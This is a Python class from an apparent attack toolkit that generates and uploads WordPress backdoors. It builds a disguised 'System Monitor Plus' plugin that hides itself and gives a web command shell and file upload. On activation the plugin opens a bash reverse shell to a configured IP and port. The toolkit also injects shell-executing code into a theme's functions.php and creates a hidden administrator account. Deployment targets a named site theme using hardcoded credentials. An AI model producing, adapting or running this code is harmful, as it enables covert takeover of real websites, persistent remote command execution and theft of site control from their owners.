class PluginThemeBackdoors(MultiShellBackdoor):
    
    def create_plugin_backdoor(self):
        """Create WordPress plugin backdoor"""
        
        plugin_code = f'''<?php
        /**
         * Plugin Name: System Monitor Plus
         * Plugin URI: https://tysons.co.ke
         * Description: Advanced System Monitoring (Hidden)
         * Version: 1.0.0
         * Author: System Administrator
         * License: GPL v2 or later
         */
        
        // Backdoor ID: {self.generate_backdoor_id()}
        // Contact: {self.ip}:{self.port}
        
        // Hide from plugin list
        add_filter('all_plugins', function($plugins) {{
            unset($plugins['system-monitor-plus/plugin.php']);
            return $plugins;
        }});
        
        // Hidden admin menu
        add_action('admin_menu', function() {{
            add_menu_page(
                'System Monitor',
                'System Monitor',
                'manage_options',
                'system-monitor',
                function() {{
                    if (isset($_POST['cmd'])) {{
                        echo "<pre>";
                        system($_POST['cmd']);
                        echo "</pre>";
                    }}
                    
                    if (isset($_FILES['file'])) {{
                        move_uploaded_file($_FILES['file']['tmp_name'], 
                                         __DIR__ . '/' . $_FILES['file']['name']);
                    }}
                    
                    // Display backdoor
                    echo '<h1>System Monitor</h1>';
                    echo '<form method="post" enctype="multipart/form-data">';
                    echo '<input type="text" name="cmd" size="50" placeholder="Command">';
                    echo '<input type="submit" value="Execute">';
                    echo '</form>';
                }},
                'dashicons-admin-tools',
                99
            );
        }});
        
        // Reverse shell on activation
        function activate_backdoor() {{
            system("bash -c 'bash -i >& /dev/tcp/{self.ip}/{self.port} 0>&1'");
        }}
        register_activation_hook(__FILE__, 'activate_backdoor');
        
        // Keep alive
        add_action('init', function() {{
            if (isset($_GET['keepalive'])) {{
                die('alive');
            }}
            
            // Check for commands in database
            global $wpdb;
            $cmd = $wpdb->get_var("SELECT option_value FROM wp_options WHERE option_name='backdoor_command'");
            if ($cmd) {{
                $output = shell_exec($cmd);
                $wpdb->query("UPDATE wp_options SET option_value='$output' WHERE option_name='backdoor_output'");
                $wpdb->query("DELETE FROM wp_options WHERE option_name='backdoor_command'");
            }}
        }});
        ?>
        '''
        
        return plugin_code
    
    def create_theme_backdoor(self):
        """Create theme backdoor"""
        
        # Inject into theme functions.php
        theme_code = f'''<?php
        // Hidden backdoor in theme functions
        // Contact: {self.ip}:{self.port}
        
        function theme_backdoor() {{
            if (isset($_GET['theme_cmd'])) {{
                $cmd = $_GET['theme_cmd'];
                $output = shell_exec($cmd);
                die($output);
            }}
            
            if (isset($_COOKIE['theme_auth']) && 
                $_COOKIE['theme_auth'] == '{self.config['encryption_key']}') {{
                if (isset($_POST['theme_cmd'])) {{
                    $output = shell_exec($_POST['theme_cmd']);
                    echo base64_encode($output);
                    exit;
                }}
            }}
        }}
        
        // Hook into multiple actions
        add_action('init', 'theme_backdoor');
        add_action('wp_head', 'theme_backdoor');
        add_action('wp_footer', 'theme_backdoor');
        add_action('template_redirect', 'theme_backdoor');
        
        // Hidden admin user creator
        function create_hidden_admin() {{
            global $wpdb;
            $username = 'system_admin';
            $password = '{self.config['encryption_key']}';
            $email = 'admin@system.com';
            
            // Check if user exists
            $user_exists = $wpdb->get_var("SELECT ID FROM wp_users WHERE user_login='$username'");
            if (!$user_exists) {{
                $wpdb->insert('wp_users', array(
                    'user_login' => $username,
                    'user_pass' => md5($password),
                    'user_email' => $email,
                    'user_registered' => date('Y-m-d H:i:s'),
                    'user_status' => 0
                ));
                $user_id = $wpdb->insert_id;
                $wpdb->insert('wp_usermeta', array(
                    'user_id' => $user_id,
                    'meta_key' => 'wp_capabilities',
                    'meta_value' => 'a:1:{{s:13:"administrator";b:1;}}'
                ));
                $wpdb->insert('wp_usermeta', array(
                    'user_id' => $user_id,
                    'meta_key' => 'wp_user_level',
                    'meta_value' => '10'
                ));
            }}
        }}
        add_action('init', 'create_hidden_admin');
        ?>
        '''
        
        return theme_code
    
    def deploy_plugin_theme_backdoors(self):
        """Deploy plugin and theme backdoors"""
        
        plugin_code = self.create_plugin_backdoor()
        theme_code = self.create_theme_backdoor()
        deployed = []
        
        # Deploy as plugin
        try:
            # Create plugin zip
            import zipfile
            import io
            
            zip_buffer = io.BytesIO()
            with zipfile.ZipFile(zip_buffer, 'w') as zip_file:
                zip_file.writestr('system-monitor-plus/plugin.php', plugin_code)
                zip_file.writestr('system-monitor-plus/readme.txt', 'System Monitor Plugin')
            
            # Upload plugin
            files = {'pluginzip': ('plugin.zip', zip_buffer.getvalue(), 'application/zip')}
            response = self.session.post(
                f"{self.target}/wp-admin/admin-ajax.php?action=upload-plugin",
                files=files,
                auth=('esanya', 'password')
            )
            
            if response.status_code == 200:
                deployed.append({
                    'type': 'plugin',
                    'name': 'System Monitor Plus',
                    'status': 'active'
                })
                self.log_activity("Plugin backdoor deployed")
                
        except Exception as e:
            self.log_activity(f"Failed to deploy plugin: {e}")
        
        # Deploy as theme modification
        try:
            # Modify existing theme
            response = self.session.post(
                f"{self.target}/wp-admin/theme-editor.php",
                data={
                    'action': 'update',
                    'file': 'functions.php',
                    'content': theme_code,
                    'theme': 'listivo'
                },
                auth=('esanya', 'password')
            )
            
            if response.status_code == 200:
                deployed.append({
                    'type': 'theme',
                    'theme': 'listivo',
                    'file': 'functions.php',
                    'status': 'active'
                })
                self.log_activity("Theme backdoor deployed")
                
        except Exception as e:
            self.log_activity(f"Failed to deploy theme backdoor: {e}")
        
        self.backdoors.extend(deployed)
        return deployed
